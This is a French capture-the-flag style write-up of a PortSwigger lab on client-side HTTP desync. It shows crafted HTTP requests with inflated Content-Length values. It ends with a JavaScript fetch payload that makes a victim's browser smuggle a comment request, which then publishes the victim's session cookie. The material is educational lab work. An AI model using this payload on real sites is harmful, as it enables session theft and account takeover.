---
icon: right-left
---

# Désynchronisation côté client (client-side desync)

### Client-side desync

{% embed url="https://portswigger.net/web-security/request-smuggling/browser/client-side-desync/lab-client-side-desync" %}

Ce laboratoire est vulnérable aux attaques de désynchronisation côté client car le serveur ignore l’en-tête _Content-Length_ pour certains endpoints. Cette faiblesse permet d’amener le navigateur de la victime à divulguer son cookie de session.\
Objectif du labo :

1. Identifier un vecteur de désynchronisation côté client avec Burp, puis vérifier qu’il est reproductible dans le navigateur.
2. Trouver un élément de l’application permettant d’injecter ou stocker du texte.
3. Combiner les deux pour forcer le navigateur de la victime à envoyer une série de requêtes inter-domaines qui divulguent son cookie.
4. Utiliser ce cookie pour accéder au compte de la victime.

#### **Analyse du comportement du serveur**

En envoyant une requête avec un _Content-Length_ volontairement gonflé, on observe que le serveur l’ignore et traite à la place le contenu suivant comme une nouvelle requête :

```http
POST / HTTP/1.1
Host: 0a69005a041eb75c828761ef00630000.h1-web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 100

GET /error HTTP/1.1
Test: hello
```

Cette réaction confirme l’existence d’une désynchronisation côté client.

<figure><img src="../../.gitbook/assets/{680DF4DB-3164-4652-B772-4EE7A4159F73}.png" alt=""><figcaption></figcaption></figure>

#### **Mise en évidence de la désync**

En configurant deux requêtes dans Burp (une simulant le client, l’autre l’attaquant) et en les envoyant en séquence, on observe que la réponse _error_ destinée à l’attaquant se retrouve envoyée au client légitime.

<figure><img src="../../.gitbook/assets/{02490C20-46C7-4361-9D44-91211F7F1356}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{3D56821C-50D6-4CC1-B2CD-D934A839F9AA}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{0C90BDA7-5943-4385-ADB9-BF53652EEC7C}.png" alt=""><figcaption></figcaption></figure>

Cela démontre que le serveur désynchronise les flux HTTP.

<figure><img src="../../.gitbook/assets/{4AA752E1-91A1-463D-8289-78153B25B313}.png" alt=""><figcaption></figcaption></figure>

#### **Exfiltration du cookie de la victime**

Pour forcer le navigateur de la victime à divulguer son cookie de session, on cible la fonctionnalité de commentaire, qui permet de stocker du texte dans l’application.

<figure><img src="../../.gitbook/assets/{76A6D773-A77F-41C2-9126-9FCFA9909348}.png" alt=""><figcaption></figcaption></figure>

On envoie une requête de commentaire avec un _Content-Length_ gonflé :

```http
POST /en/post/comment HTTP/1.1
Host: 0a69005a041eb75c828761ef00630000.h1-web-security-academy.net
Content-Type: application/x-www-form-urlencoded
Content-Length: 118

csrf=5eEtViEnAhAKWZz68JwV8leC2rJYFIAf&postId=1&comment=tst&name=tst&email=tst%40test.com&website=http%3A%2F%2Ftest.com
```

```http
csrf=5eEtViEnAhAKWZz68JwV8leC2rJYFIAf&postId=1&name=tst&email=tst%40test.com&website=http%3A%2F%2Ftest.com&comment=tst
```

En augmentant ce champ (par exemple à 500), le commentaire publié révèle alors le cookie de session du compte connecté.

<figure><img src="../../.gitbook/assets/{07C583E5-FBD9-4ABA-803D-27107F523D94}.png" alt=""><figcaption></figcaption></figure>

#### **Automatisation via un script JavaScript**

Pour transformer l’attaque en exploit utilisable par la victime, on construit une requête smuggled encapsulée dans un script :

```javascript
<script>
smuggledRequest = [
    "POST /en/post/comment HTTP/1.1",
    "Host: 0a69005a041eb75c828761ef00630000.h1-web-security-academy.net",
    "Cookie: session=beALzw9m2Bqn8tBscGI4yK0O6TMWbOuz",
    "Content-Type: application/x-www-form-urlencoded",
    "Content-Length: 850",
    "",
    "csrf=5eEtViEnAhAKWZz68JwV8leC2rJYFIAf&postId=4&name=test&email=test@test.com&website=https://test.com&comment=test"
].join('\r\n')

fetch("https://0a69005a041eb75c828761ef00630000.h1-web-security-academy.net", {
    method: "POST",
    body: smuggledRequest,
    credentials: 'include',
    mode: 'no-cors'
});
</script>
```

Ce payload entraîne l’envoi automatique de la requête _smuggled_ par le navigateur de la victime.

<figure><img src="../../.gitbook/assets/{6AB6D4FD-EB8B-4D03-B89E-463D7285F2A5}.png" alt=""><figcaption></figcaption></figure>

Le cookie de session dérobé apparaît ensuite dans la section des commentaires.

<figure><img src="../../.gitbook/assets/{3273F477-97BC-4699-AC82-83FE51CE6613}.png" alt=""><figcaption></figcaption></figure>
